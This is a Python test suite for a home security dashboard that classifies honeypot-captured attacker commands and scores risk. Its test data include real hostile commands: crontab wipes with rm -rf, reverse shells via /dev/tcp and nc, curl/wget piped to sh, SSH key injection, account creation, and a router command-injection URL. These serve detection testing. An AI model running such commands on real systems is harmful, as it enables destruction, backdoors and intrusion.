"""資安中心：攻擊分析（做到哪一步、手法、目的、同一套工具）和風險判讀（分數和理由）。"""
from __future__ import annotations

import json
import time
from collections import Counter

import pytest

pytest.importorskip("fastapi")

from sechub import risk, tactics as tc  # noqa: E402
from sechub import story as st  # noqa: E402
from tests.test_passkey import mod  # noqa: E402,F401
from tests.test_sechub import client, sec  # noqa: E402,F401
from tests.test_sechub_story import NOW, src, visitor  # noqa: E402

# 誘餌真的收到過的指令
MINER = ["uname -s -v -n -r -m", "nproc ", 'nvidia-smi -q | grep "Product Name"', "crontab -r ; rm -rf /var/tmp/.* /tmp/.* ; ps aux | awk '$3 > 40.0 && $11 !~ /sshd/ {print $2}'",
         "crontab -r ; chattr -iae ~/.ssh/authorized_keys >/dev/null 2>&1 ; cd /var/tmp ; rm -rf /dev/shm/.x /tmp/.diicot"]
MIRAI = ["enable", "system", "shell", "/bin/busybox cat /bin/ls|head -n 1", ">/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/tmp/.x&&cd /tmp;/bin/busybox echo ok"]
TG = ["ls -la ~/.local/share/TelegramDesktop/tdata /dev/ttyGSM* /var/spool/sms/*", "ps -ef | grep '[Mm]iner'"]


def acts(cmds=(), paths=(), **kw):
    return {**tc.empty(), "cmds": Counter(cmds), "paths": Counter(paths), **kw}


def ids(an):
    return {t["id"] for t in an["tech"]}


def test_steps_and_goals_from_real_commands():
    a = tc.analyze(acts(MINER, logins=40, shells=3, knocks=2))
    assert a["stage"] == tc.STAY and a["reached"] == [True, True, True, False, True, False] and a["intent"][0] == "mine" and {"hw", "sys", "clean", "key", "guess", "in", "knock"} <= ids(a)
    b = tc.analyze(acts(MIRAI, logins=5, shells=1))
    assert b["stage"] == tc.RUN and b["intent"] == ["botnet"] and {"cli", "arch", "write"} <= ids(b)
    c = tc.analyze(acts(TG, shells=1))
    assert c["stage"] == tc.USE and c["intent"][0] == "steal" and "mine" in c["intent"]
    d = tc.analyze(acts(["curl ipinfo.io/org", "echo Hi | cat -n", "wget http://1.2.3.4/x.sh; chmod +x x.sh"], shells=1))
    assert ids(d) >= {"where", "trap", "get"} and d["intent"] == ["own"]
    assert tc.analyze(acts(["ls", "pwd", "exit"], shells=1))["intent"] == []  # 對不上的不硬猜


def test_paths_and_owned_gear():
    a = tc.analyze(acts(paths=[("GET", "/Main_Login.asp"), ("GET", "/webman/index.cgi"), ("GET", "/cgi-bin/login.cgi"), ("CONNECT", "httpbin.org:443"), ("GET", "http://api.ipify.org/?format=json"), ("GET", "/")]))
    assert a["own"] == ["asus-router", "synology-nas"] and {"proxy", "asus", "syno", "page", "login"} <= ids(a) and a["stage"] == tc.USE
    assert {"gpon", "mcp"} <= ids(tc.analyze(acts(paths=[("POST", "/GponForm/diag_Form?images/"), ("POST", "/mcp")])))
    assert not a["real"] and not a["real_try"]
    look = tc.analyze(acts(door=Counter({"trap": 2}), door_paths=["/"]))
    probe = tc.analyze(acts(door=Counter({"trap": 2}), door_paths=["/../../etc/passwd"]))
    canary = tc.analyze(acts(door=Counter({"canary": 1})))
    assert look["real"] and not look["real_try"] and probe["real_try"] and "canary" in ids(canary) and canary["real_try"]
    assert tc.analyze(tc.empty())["tech"][0]["id"] == "touch"
    spray = tc.analyze(acts(paths=[("GET", p) for p in ("/Main_Login.asp", "/remote/login", "/wp-login.php")]))
    only = tc.analyze(acts(paths=[("GET", p) for p in ("/Main_Login.asp", "/", "/login")]))
    assert spray["own"] == [] and spray["spray"] and only["own"] == ["asus-router"] and not only["spray"]  # 別的牌子也一起試：不算專門找你家的


def test_same_kit_is_one_group():
    a = {"1.1.1.1": acts(MINER), "5.5.5.5": acts(MINER), "9.9.9.9": acts(["uname -a", "ls"]), "9.9.9.8": acts(["id"]), "7.7.7.7": acts(relays=Counter({"62.210.131.144:2535": 3})),
         "8.8.4.1": acts(relays=Counter({"62.210.131.144:2535": 9})), "6.6.6.6": acts(relays=Counter({"1.1.1.1:53": 3})), "6.6.7.7": acts(relays=Counter({"1.1.1.1:53": 3}))}
    got = tc.campaigns(a, a, st._p24)
    assert ["1.1.1.1", "5.5.5.5"] in got and ["7.7.7.7", "8.8.4.1"] in got and ["9.9.9.8", "9.9.9.9"] in got  # 同一套指令、同一個跳板目標、同一個網段
    assert ["6.6.6.6"] in got and ["6.6.7.7"] in got  # 大家都拿 1.1.1.1 來測，不算同一夥
    assert tc.merge([tc.analyze(a["1.1.1.1"]), tc.analyze(a["7.7.7.7"])])["stage"] == tc.USE


def test_funnel():
    parts = [tc.analyze(acts(MINER, logins=3, shells=1)), tc.analyze(acts(logins=9)), tc.analyze(acts(door=Counter({"trap": 1}), door_paths=["/"]))]
    f = {x["name"]: x["ips"] for x in tc.funnel(parts, 500)}
    assert f == {"找門": 500, "試門": 2, "看環境": 1, "動手": 0, "留後門": 1, "拿來用": 0, "碰到真的 App": 1}


F = {"days": 1, "ips": 1, "actor": None, "blocked": False, "research": False, "linked": [], "real_ips": 0, "own": {"asus-router": "ASUS 路由器"}, "quiet_days": 0}


def test_outside_risk_reasons():
    deep = tc.analyze(acts(MINER, logins=40, shells=3))
    r = risk.outside(deep, F)
    assert r["level"] == "low" and r["score"] == 17 and [w["pts"] for w in r["why"]] == [34, -17] and "只碰到誘餌" in r["why"][1]["text"]
    assert risk.outside(deep, {**F, "blocked": True, "quiet_days": 9})["score"] == risk.LOW  # 做過事的不會扣到變成「記錄」
    real = tc.analyze(acts(door=Counter({"trap": 9}), door_paths=["/Main_Login.asp"]))
    r = risk.outside(real, {**F, "real_ips": 2, "days": 4})
    assert r["level"] == "high" and {"在你家真的入口找你家有的設備：ASUS 路由器", "4 天都回來"} <= {w["text"] for w in r["why"]}
    assert risk.outside(real, {**F, "blocked": True, "quiet_days": 8})["score"] == 45 - 20
    canary = risk.outside(tc.analyze(acts(door=Counter({"canary": 1}))), F)
    assert canary["level"] == "mid" and canary["score"] == 45
    linked = risk.outside(deep, {**F, "linked": ["廚燈"], "blocked": True})
    assert linked["level"] == "high" and linked["score"] == 84 and "廚燈" in linked["why"][-1]["text"]  # 家裡有裝置連過去：不打折
    assert risk.outside(tc.analyze(acts(paths=[("GET", "/")])), {**F, "research": True})["level"] == "info"
    person = risk.outside(deep, {**F, "actor": {"type": "person", "sure": "mid"}, "ips": 6})
    assert {"像真人在操作，不是亂掃的程式", "同一套工具換了 6 個 IP"} <= {w["text"] for w in person["why"]}


def step(sign, text="x", by="電腦回報"):
    return {"t": 1, "by": by, "text": text, "level": "mid", "done": False, "sign": sign}


def test_inside_risk_reasons():
    assert risk.inside("廚燈", [], [])["score"] == 0
    one = risk.inside("廚燈", [step("new_place")], [])
    assert one["level"] == "low" and one["score"] == 12
    lure = risk.inside("廚燈", [step("lure_login", by="家裡的誘餌")], [])
    assert lure["level"] == "mid" and lure["score"] == 55
    both = risk.inside("NAN LAPTOP", [step("lure_scan", by="家裡的誘餌"), step("block_out", by="路由器"), step("new_port")], ["遠端管理（WinRM）開著"])
    why = [w["text"] for w in both["why"]]
    assert both["level"] == "high" and any("3 種不同的偵測" in w for w in why) and "裡面有帳號和個人資料" in why and any("WinRM" in w for w in why)
    assert risk.inside("樹莓派", [step("note")], ["x"])["score"] == 4  # 小事不會因為這台重要就變大
    assert risk.machine_sign({"what": "logins", "level": "high"}) == "login_abroad" and risk.machine_sign({"what": "keys", "level": "high"}) == "key"
    assert risk.finding_sign({"kind": "router", "title": "有人用 SSH 登入路由器"}) == "router_ssh" and risk.finding_sign({"kind": "host", "sev": "mid"}) == "host_mid"
    assert set(risk.MACHINE.values()) <= set(risk.SIGNS)


BAD, PEER, OTHER = "79.124.49.134", "45.9.1.1", "77.1.1.1"


def world(**kw):
    a = {BAD: acts(MINER, logins=30, shells=2), PEER: acts(MINER, logins=5, shells=1), OTHER: acts(logins=6, shells=1), "66.1.1.1": acts(logins=4, shells=1), "66.2.2.2": acts(logins=4, shells=1)}
    v = lambda: visitor(NOW - 4000, NOW - 3000, logins=30, shells=2, cmds=5, **{"in": NOW - 3500})  # noqa: E731
    base = dict(decoy={ip: v() for ip in a}, acts=a, an={ip: tc.analyze(x) for ip, x in a.items()}, actor={BAD: {"type": "batch", "sure": "high", "why": []}}, days={BAD: {1, 2, 3}},
                blocked=lambda ip: "Spamhaus" if ip == PEER else None, own={}, weak={})
    return src(**{**base, **kw})


def test_story_groups_ranks_and_folds():
    ms = st.build(world(), [], NOW)
    gang, rest = ms
    assert gang["ips"] == [PEER, BAD] and gang["n_ips"] == 2 and "2 個 IP" in gang["who"] and gang["title"] == "想挖礦、想控制這台機器，做到「留後門」"
    assert not gang["open"] and gang["risk"]["level"] == "low" and gang["an"]["blocked"] == 1 and gang["an"]["actor"]["type"] == "batch" and "只碰到誘餌" in gang["result"]
    assert [m["need"] for m in ms] == ["none", "none"] and all(m["result"].endswith("不用處理。") for m in ms)  # 沒有打開的：一律「不用處理」
    assert rest["key"] == "out:plain" and rest["n_ips"] == 3 and "另外 3 個來源" == rest["who"] and "猜了" in rest["steps"][0]["text"]  # 普通的合成一列，排最後


def test_story_opens_when_risk_is_not_low():
    s = world(links=[{"t": NOW - 60, "mac": "AA", "name": "廚燈", "ip": BAD, "port": 443, "did": "猜過密碼"}])
    ms = st.build(s, [], NOW)
    out = next(m for m in ms if m["side"] == "out" and BAD in m["ips"])
    home = next(m for m in ms if m["side"] == "in")
    assert out["open"] and out["level"] == "high" and "廚燈" in out["result"] and out["an"]["linked"] == ["廚燈"]
    assert out["need"] == "do" and "要處理：先把那台斷網" in out["result"] and home["need"] == "do" and home["result"].startswith("要處理：")  # 只有你能動手的：要處理
    assert home["open"] and home["risk"]["score"] == 65 and home["steps"][0]["ip"] == BAD and ms[0] is out  # 分數高的排前面
    weak = st.build(world(inside=[("NAS", st._step(NOW - 9, "家裡的誘餌", "想登入", "high", sign="lure_login"))], weak={"NAS": ["CVE-1 還沒修"]}), [], NOW)[0]
    assert weak["side"] == "in" and weak["risk"]["level"] == "high" and [w["pts"] for w in weak["risk"]["why"]] == [55, 8, 8]


def test_old_medium_risk_is_history():
    def at(age):
        t = NOW - age
        a = {BAD: acts(door=Counter({"trap": 3}), door_paths=["/Main_Login.asp"])}
        s = src(door={BAD: {"first": t, "last": t, "kinds": Counter({"trap": 3}), "paths": ["/Main_Login.asp"]}}, acts=a, an={BAD: tc.analyze(a[BAD])}, own={"asus-router": "ASUS 路由器"})
        return st.build(s, [], NOW)[0]
    new, old = at(3600), at(9 * 86400)
    assert new["open"] and new["risk"]["score"] == 45 and new["an"]["own"] == ["ASUS 路由器"] and "確認它是最新版" in new["result"] and new["need"] == "do"
    assert not old["open"] and old["risk"]["score"] == 35 and old["need"] == "none"  # 很久以前、之後沒再來：留著看，不再請你處理


def test_need_is_one_of_three_and_follows_open():
    """要不要你動手只有三句（要處理／看一下／不用處理）：打開的才會是前兩句，結論那一句裡一定有同一句話；要處理的排最前面。"""
    ms = st.build(world(links=[{"t": NOW - 60, "mac": "AA", "name": "廚燈", "ip": BAD, "port": 443, "did": "猜過密碼"}]), [], NOW)
    assert all(m["need"] in st.NEED for m in ms) and all((m["need"] != "none") == m["open"] for m in ms)
    assert all(st.NEED[m["need"]] in m["result"] for m in ms)
    order = [list(st.NEED).index(m["need"]) for m in ms]
    assert order == sorted(order)


@pytest.fixture
def live(sec, monkeypatch):  # noqa: F811
    monkeypatch.setattr(sec.bridge, "raw", lambda m, p, b=None, timeout=60: (200, b"{}"))
    now = time.time()
    rows = [(now - 500 + i, BAD, "ssh", "login", "root", "123456", None, None, None, None, "SSH-2.0-Go", None) for i in range(20)]
    rows += [(now - 400, BAD, "ssh", "shell", "root", "1", None, None, None, None, None, None)]
    rows += [(now - 390 + i, BAD, "ssh", "cmd", None, None, None, None, None, None, None, c) for i, c in enumerate(MINER)]
    rows += [(now - 300, OTHER, "http", "request", None, None, "/Main_Login.asp", "GET", "Mozilla/5.0 zgrab/0.x", None, None, None)]
    with sec.intel._lock:
        sec.intel.db.executemany("INSERT INTO decoy VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", rows)
        sec.intel.db.execute("INSERT INTO knock (day, ip, proto, port, pkts) VALUES (?, ?, 'tcp', 22, 3)", (time.strftime("%Y-%m-%d"), BAD))
        sec.intel.db.commit()
    sec.ctx["devs"] = [{"name": "RT-BE92U-27D0", "mac": "60:CF:84:41:27:D0", "ip": "10.0.2.1", "vendor": "ASUSTek"}, {"name": "廚燈", "mac": "AA:BB:CC:00:00:01", "ip": "10.0.2.119", "plug": True}]
    return sec


def test_api_analysis_and_entities(live):
    c = client(live)
    a = c.get("/api/analysis").json()
    f = {x["name"]: x["ips"] for x in a["funnel"]}
    assert a["sources"] == 2 and f["留後門"] == 1 and f["試門"] == 2 and f["找門"] == 2
    tech = {t["id"]: t for t in a["tech"]}
    assert tech["clean"]["top"] == [BAD] and tech["guess"]["name"] == "猜密碼" and tech["asus"]["ips"] == 1 and a["goal"][0]["ips"] == 1
    m = next(m for m in c.get("/api/stories").json()["stories"] if BAD in m.get("ips", []))
    assert m["an"]["stage"] == tc.STAY and m["risk"]["word"] == "低"
    e = c.get(f"/api/entity?ip={BAD}").json()
    assert e["an"]["stage"] == tc.STAY and e["knock"] == [22] and e["pairs"] == ["root / 123456"] and e["stories"][0]["key"] == m["key"] and e["stories"][0]["need"] == m["need"] and e["actor"]["type"] == "batch" and e["blocked"] is None
    assert any(t["id"] == "clean" and "crontab -r" in t["eg"] for t in e["an"]["tech"])
    own = next(m for m in c.get("/api/stories").json()["stories"] if OTHER in m.get("ips", []))
    assert own["an"]["own"] == ["ASUS 路由器"] and any("你家有的那種設備" in w["text"] for w in own["risk"]["why"])
    assert not own["an"]["research"] and own["risk"]["score"] == 15  # 瀏覽器名稱自己寫 zgrab：不會因此被當成「研究單位的普查」
    d = c.get("/api/entity?dev=廚燈").json()
    assert d["type"] == "插座" and d["ip"] == "10.0.2.119" and d["stories"] == [] and d["machine"] is None
    for q, code in (("ip=10.0.2.5", 400), ("ip=x", 400), ("dev=沒有這台", 404), ("", 404)):
        assert c.get(f"/api/entity?{q}").status_code == code, q
    assert client(live, token=None).get(f"/api/entity?ip={BAD}").status_code == 401 and client(live, token=None).get("/api/analysis").status_code == 401
    assert "all_ips" not in json.dumps(c.get("/api/stories").json())  # 完整的 IP 名單只在伺服器裡用
    assert a["days"] == 14 and a["todo"] == 0  # 沒給天數：跟「事件」同一段時間
    # 攻擊情報頁的切換：給幾天就真的只算幾天，回來的 days 也是那個數字（不會「說 7 天、其實看 14 天」）
    with live.intel._lock:
        live.intel.db.execute("INSERT INTO decoy VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", (time.time() - 3 * 86400, "203.0.113.77", "ssh", "login", "root", "x", None, None, None, None, None, None))
        live.intel.db.commit()
    one, week = c.get("/api/analysis?days=1").json(), c.get("/api/analysis?days=7").json()
    assert (one["days"], one["sources"]) == (1, 2) and (week["days"], week["sources"]) == (7, 3)
    assert c.get("/api/analysis?days=999").json()["days"] == 30


def test_blocked_follows_the_real_list_and_is_fresh(live):
    """「封了沒」照真的送到路由器的清單算：過期的、你說不要封的不算；剛按完封鎖馬上看得到（不等快取）。"""
    import asyncio

    now = time.time()
    live.fw.s["manual"] = {"79.124.49.0/24": {"t": 1, "why": "x"}}
    live.fw.s["ai_allow"] = [OTHER]
    live.fw.s["ai_block"] = {OTHER: {"t": now, "why": "x"}, "45.9.1.1": {"t": now, "why": "x"}, "45.9.2.2": {"t": 1, "why": "很久以前"}}
    b = live.blocked_fn()
    assert b(BAD) == "你自己封鎖的網段" and b(OTHER) is None and "Claude" in b("45.9.1.1") and b("1.2.3.4") is None and b("x") is None
    assert b("45.9.2.2") is None  # 30 天前封的已經過期，路由器上沒有了
    live.keep = 300  # 平常的設定（測試裡預設每次重算）
    first = live.analysis(now)
    assert live.analysis(now + 30) is first and live.analysis(now + 400) is first  # 整理好的留著；快過期時背景會重算，看的人多等一下也不用自己算
    assert live.analysis(now + 30, fresh=True) is not first and live.analysis(now + 500) is not live.analysis(now + 30)  # 背景重算；真的太舊就自己算
    live.keep = 0
    live.fw.s["manual"] = {}
    live._stale()
    assert live.entity_ip(BAD, now)["blocked"] is None and live.entity_ip(BAD, now)["can_block"]
    asyncio.run(live.block(BAD, "看過了"))
    e = live.entity_ip(BAD, now)
    assert e["blocked"] == "你自己封鎖的" and e["manual"] == BAD  # 剛封完：面板馬上說封了；只封一個位址不叫「網段」，面板上可以直接解除
    asyncio.run(live.unblock_net(BAD))
    e = live.entity_ip(BAD, now)
    assert e["blocked"] is None and e["manual"] is None
    live.fw.s["manual"] = {"79.124.49.0/24": {"t": 1, "why": "x"}}
    live._stale()
    assert live.entity_ip(BAD, now)["manual"] == "79.124.49.0/24"  # 在一整段裡：面板說是哪一段，不給「解除這一個」


def test_new_command_rules_read_is_not_change():
    """看一個檔案跟改它是兩回事；以前看不到的手法（反向 shell、加帳號、直接接到 sh）現在認得。"""
    def one(cmd):
        return {t["id"]: t for t in tc.analyze(acts([cmd], shells=1))["tech"] if t["id"] != "in"}
    for cmd in ("crontab -l", "cat ~/.ssh/authorized_keys", "cat ~/.profile", "ls -la /etc/cron.d"):
        assert set(one(cmd)) == {"peek"} and tc.analyze(acts([cmd], shells=1))["stage"] == tc.LOOK, cmd  # 只是看：不是「留後門」
    for cmd, i in (('echo "ssh-rsa AAAAB3Nza x" >> ~/.ssh/authorized_keys', "key"), ("echo x >> ~/.bashrc", "boot"), ('(crontab -l; echo "* * * * * /tmp/x") | crontab -', "boot"),
                   ("crontab /tmp/c", "boot"), ("useradd -m -s /bin/bash sys", "user"), ("echo root:Pass123 | chpasswd", "user")):
        assert i in one(cmd) and tc.analyze(acts([cmd], shells=1))["stage"] == tc.STAY, cmd
    for cmd, i in (("curl example.net/x | sh", "get"), ("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "back"), ("nc -e /bin/sh 1.2.3.4 9001", "back"), ("./payload", "exec"), ("/tmp/.x86 &", "exec")):
        assert i in one(cmd) and tc.analyze(acts([cmd], shells=1))["stage"] == tc.RUN, cmd
    assert "tg" not in one("wget http://1.2.3.4/testdata") and "tg" in one("ls ~/.local/share/TelegramDesktop/tdata")  # tdata 要是完整的字
    assert one("su") == {} and one("sh") == {} and tc.analyze(acts(["su"], shells=1))["intent"] == []  # 一個 su、一個 sh 看不出什麼
    assert one("pkill -9 nginx")["clean"]["intent"] is None and one("pkill -9 xmrig")["evict"]["intent"] == "mine"  # 砍程式不等於挖礦
    assert not one("cd /tmp/") and not one("ls /tmp/") and "user" not in one("cat /etc/passwd")
    known = tc.analyze(acts(["uname -a", "foo --bar"], shells=1))
    assert known["cmds"] == 2 and known["unknown"] == 1  # 對不上規則的指令要數得出來（不能說它「什麼都沒做」）


def test_long_or_many_commands_do_not_slow_analysis():
    began = time.time()
    a = tc.analyze(acts(["wget " * 20000, "curl " * 20000 + "| sh"] + [f"echo {i}" for i in range(5000)], shells=1))
    assert time.time() - began < 2 and a["cmds"] == 5002 and a["unknown"] >= 4700


def test_exploit_on_own_gear_scores_at_least_a_look():
    """對你家有的那種設備直接送攻擊指令，不能比只看它的登入頁分數低；/login.cgi 很多牌子都有，不算在找 ASUS。"""
    look = tc.analyze(acts(paths=[("GET", "/Main_Login.asp")]))
    hit = tc.analyze(acts(paths=[("GET", "/Main_Login.asp?x=;wget http://1.2.3.4/a;chmod 777 a")]))
    assert look["own"] == hit["own"] == ["asus-router"] and hit["own_hit"] and not look["own_hit"] and "exploit" in ids(hit)
    assert risk.outside(hit, F)["score"] > risk.outside(look, F)["score"]
    assert tc.analyze(acts(paths=[("POST", "/login.cgi")]))["own"] == []
    door = tc.analyze(acts(door=Counter({"unknown": 1}), door_paths=["/Main_Login.asp?x=;wget http://1.2.3.4/a"]))
    assert door["own_real"] == ["asus-router"] and door["real_try"] and risk.outside(door, F)["score"] == 10 + 15 + 20 + 10


def test_auth_failures_at_the_real_door_count():
    """在真的登入流程裡失敗（驗證碼、指紋、不是原本的瀏覽器、連結無效、裝置沒核准）＝在真的入口試過東西。"""
    for kind in tc.AUTH:
        a = tc.analyze(acts(door=Counter({kind: 3})))
        assert a["real_try"] and "auth" in ids(a) and "3 次" in a["tech"][0]["text"], kind
        assert risk.outside(a, F)["score"] == 25
    assert not tc.analyze(acts(door=Counter({"unknown": 3})))["real_try"]
    assert tc.acted(tc.analyze(acts(door=Counter({"code": 1})))) and not tc.acted(tc.analyze(acts(door=Counter({"unknown": 9}), door_paths=["/"])))


def test_score_is_the_sum_of_reasons_and_decoy_only_stays_low():
    """畫面列的每一條加起來就是總分；沒有在你家真的東西上試過的（只碰誘餌，或在真的入口只看了一眼）最高到「低」，不會請你處理。"""
    import itertools

    sources = [acts(), acts(logins=9), acts(MINER, logins=40, shells=3), acts(TG, shells=1), acts(paths=[("GET", "/Main_Login.asp?cmd=wget x")]),
               acts(TG + MINER, shells=2, relays=Counter({"5.6.7.8:25": 3}), paths=[("GET", "/Main_Login.asp")])]
    doors = [{}, {"door": Counter({"unknown": 1}), "door_paths": ["/"]}, {"door": Counter({"trap": 2}), "door_paths": ["/.env"]}, {"door": Counter({"canary": 1})}, {"door": Counter({"code": 2})}]
    actor = {"type": "person", "sure": "high"}
    seen = 0
    for a, d, days, who, n, blocked, quiet, real_ips, research, linked in itertools.product(sources, doors, (1, 5), (None, actor), (1, 8), (False, True), (0, 9), (0, 2), (False, True), ([], ["廚燈"])):
        an = tc.analyze({**a, **d})
        r = risk.outside(an, {**F, "days": days, "actor": who, "ips": n, "blocked": blocked, "quiet_days": quiet, "real_ips": real_ips, "research": research, "linked": linked})
        assert r["score"] == sum(w["pts"] for w in r["why"]) and 0 <= r["score"] <= 100 and all(isinstance(w["pts"], int) for w in r["why"])
        engaged = bool(linked or real_ips or an["real_try"])
        if not engaged:
            seen += 1
            assert r["score"] < risk.MID, (r, d)  # 怎麼加都到不了「中」
        if linked:
            assert r["score"] >= 55 and not any(w["pts"] < 0 and "最高" not in w["text"] for w in r["why"])  # 家裡有裝置連過去：不打折、不扣分
    assert seen > 100
    deep = tc.analyze(acts(TG + MINER, shells=2, logins=50))
    peek = tc.analyze({**acts(TG + MINER, shells=2, logins=50), "door": Counter({"unknown": 1}), "door_paths": ["/"]})
    a, b = risk.outside(deep, {**F, "days": 5, "actor": actor, "ips": 9}), risk.outside(peek, {**F, "days": 5, "actor": actor, "ips": 9})
    assert a["score"] == b["score"] == 29 and a["level"] == b["level"] == "low"  # 在真的 App 看一眼，不會讓它從「低」跳到「高」
    tried = tc.analyze({**acts(TG + MINER, shells=2, logins=50), "door": Counter({"trap": 1}), "door_paths": ["/.env"]})
    assert risk.outside(tried, {**F, "days": 5, "actor": actor, "ips": 9})["level"] == "high"  # 在真的入口試過東西：兩邊都照算


def test_research_is_by_registration_and_never_for_real_things():
    only_look = tc.analyze(acts(paths=[("GET", "/")]))
    assert risk.outside(only_look, {**F, "research": True})["score"] == 3
    tried = tc.analyze(acts(door=Counter({"trap": 1}), door_paths=["/.env"]))
    assert risk.outside(tried, {**F, "research": True})["score"] == 25  # 在真的入口試東西：就算登記是研究單位也照算
    assert risk.outside(only_look, {**F, "research": True, "real_ips": 1})["score"] >= 20


def test_grouping_does_not_depend_on_order_or_popular_sites():
    short = ["cat /proc/cpuinfo | grep name", "free -m | grep Mem | awk x"]  # 兩行不長的指令：共用 2 個才算同一套
    a = {"1.0.0.9": acts(["uname -a"]), "2.0.0.9": acts(short), "3.0.0.9": acts(short), "4.0.0.9": acts([short[0]])}
    got = tc.campaigns(a, a, st._p24)
    assert ["2.0.0.9", "3.0.0.9"] in got and ["4.0.0.9"] in got  # 名單上的第一個不是同一夥：後面兩個還是要合在一起
    web = {"5.0.0.1": acts(relays=Counter({"www.google.com:443": 2})), "6.0.0.1": acts(relays=Counter({"www.google.com:443": 2})),
           "7.0.0.1": acts(relays=Counter({"shop.example-store.tw:443": 1})), "8.0.0.1": acts(relays=Counter({"shop.example-store.tw:443": 1}))}
    assert len(tc.campaigns(web, web, st._p24)) == 4  # 都拿同一個網站來測：不算同一夥
    big = {f"9.{i}.0.1": acts(MINER) for i in range(60)}
    assert len(tc.campaigns(big, big, st._p24)) == 1  # 很長的指令一模一樣：60 個來源也是同一套工具（以前超過 40 個就整批不算）
    m = tc.merge([tc.analyze(acts(logins=5)), tc.analyze(acts(logins=7))])
    assert m["tech"][0]["n"] == 12 and "12 次" in m["tech"][0]["text"]  # 合起來的說法用合起來的數字


def test_link_expires_and_closing_the_device_clears_it():
    """「家裡的裝置連過這個來源」的加分只算最近 14 天；你確認那台沒問題（那件事結案）之後，同一個來源再來敲門也不會又變成高風險。"""
    link = {"t": NOW - 60, "mac": "AA", "name": "廚燈", "ip": BAD, "port": 443, "did": "猜過密碼"}
    s = world(links=[link])
    ms = st.build(s, [], NOW)
    out, home = next(m for m in ms if m["side"] == "out" and BAD in m["ips"]), next(m for m in ms if m["side"] == "in")
    done = st.build(s, [[out["base"], out["t"], out["last"]]], NOW)
    assert not next(m for m in done if m["side"] == "out" and BAD in m["ips"])["open"]  # 外面那一件結案
    ok = st.build(s, [[home["base"], home["t"], home["last"]]], NOW)
    out2 = next(m for m in ok if m["side"] == "out" and BAD in m["ips"])
    assert out2["an"]["linked"] == [] and not out2["open"] and out2["risk"]["level"] == "low"  # 家裡那一件結案＝你確認過那台：外面那一件不再加 50 分
    old = st.build(world(links=[{**link, "t": NOW - 60 * 86400}]), [], NOW)
    assert all(m["side"] == "out" and not m["open"] and not (m.get("an") or {}).get("linked") for m in old)  # 兩個月前連過的：不算了


def test_fold_keeps_real_things_out_and_says_what_happened():
    look = lambda: acts(["uname -a"], logins=4, shells=1)  # noqa: E731
    a = {"66.1.1.1": look(), "66.2.2.2": look(), "66.3.3.3": acts(logins=4, shells=1), "66.4.4.4": acts(["./x --quiet-mode"], logins=4, shells=1), "66.5.5.5": acts(logins=4, shells=1)}
    v = lambda: visitor(NOW - 4000, NOW - 3000, logins=4, shells=1, cmds=1, **{"in": NOW - 3500})  # noqa: E731
    marked = {"t": NOW - 3600, "kind": "router", "sev": "mid", "title": IPS_TITLE, "detail": "外面的 66.5.5.5 對樹莓派（10.0.2.77）發動 8 次攻擊", "mark": {"v": "real"}}
    s = src(decoy={ip: v() for ip in a}, acts=a, an={ip: tc.analyze(x) for ip, x in a.items()}, findings=[marked], own={}, weak={}, blocked=lambda ip: None)
    ms = st.build(s, [], NOW)
    fold = next(m for m in ms if m["key"] == "out:plain")
    assert fold["n_ips"] == 3 and "66.4.4.4" not in fold["all_ips"] and "66.5.5.5" not in fold["all_ips"]  # 打過看不懂的指令的、你標成真的的：自己一列
    assert "最多只看了一下是什麼系統" in fold["steps"][0]["text"] and "什麼都沒做" not in fold["steps"][0]["text"]
    assert ms[-1]["key"] == "out:plain" and any(x.get("real") for x in next(m for m in ms if "66.5.5.5" in m["ips"])["steps"])


def test_router_hit_is_not_called_decoy_when_the_real_app_was_touched():
    f = {"t": NOW - 3600, "kind": "router", "sev": "mid", "title": IPS_TITLE, "detail": f"外面的 {BAD} 對樹莓派（10.0.2.77）發動 8 次攻擊"}
    decoy = {BAD: visitor(NOW - 3700, NOW - 3500, logins=8)}
    assert st.aimed_at_decoy(f, src(decoy=decoy)) == BAD
    door = {BAD: {"first": NOW - 3650, "last": NOW - 3600, "kinds": Counter({"unknown": 1}), "paths": ["/"]}}
    assert st.aimed_at_decoy(f, src(decoy=decoy, door=door)) is None  # 同時也碰了真的 App：路由器擋下的那一次不能當成只是在打誘餌
    # 那天它也敲了誘餌以外的埠（還沒碰到 App 就被路由器擋掉）：一樣不能當成只是在打誘餌
    day = time.strftime("%Y-%m-%d", time.localtime(f["t"]))
    knock = lambda ports: {BAD: {"days": {day: ports}, "ports": len(ports), "first": NOW - 5000}}  # noqa: E731
    assert st.aimed_at_decoy(f, src(decoy=decoy, knock=knock({12222, 9443}))) is None
    assert st.aimed_at_decoy(f, src(decoy=decoy, knock=knock({12222}))) == BAD


def test_assets_need_whole_words():
    hit = [step("lure_scan", by="家裡的誘餌")]
    for name in ("Smart-TV", "Jonas iPhone", "Dynasty"):
        assert len(risk.inside(name, hit, [])["why"]) == 1, name
    for name in ("RT-BE92U", "NAS", "Synology DS220", "LAPTOP-ABC", "樹莓派"):
        assert len(risk.inside(name, hit, [])["why"]) == 2, name


IPS_TITLE = "路由器擋下外面對樹莓派的攻擊"


def test_core_real_door_lan_device_and_privacy(live, monkeypatch):
    """資安中心整個串起來：真的入口每一種網址都看、家裡的裝置碰誘餌算家裡的事、家人的位址不給看、只有敲門紀錄的不給一鍵封鎖、家庭中控連不上也看得到。"""
    now = time.time()
    c = client(live)
    fam, knocker = "42.70.12.248", "93.184.216.34"
    paths = [f"/page{i}" for i in range(12)] + ["/Main_Login.asp?cmd=wget http://1.2.3.4/x"]  # 先丟 12 個普通的網址，攻擊放在第 13 個
    door = [{"src": "入口", "t": now - 200 + i, "ip": "45.33.32.156", "kind": "unknown", "path": p} for i, p in enumerate(paths)]
    door += [{"src": "入口", "t": now - 100, "ip": fam, "kind": "code", "path": "/login"}]
    rows = live.vault.rows
    monkeypatch.setattr(live.vault, "rows", lambda src, since: [*rows(src, since), *door])
    with live.intel._lock:
        live.intel.db.execute("INSERT INTO decoy VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", (now - 50, fam, "ssh", "login", "eric", "my-real-password", None, None, None, None, None, None))
        live.intel.db.execute("INSERT INTO decoy VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", (now - 90 * 86400, BAD, "ssh", "login", "old", "very-old", None, None, None, None, None, None))
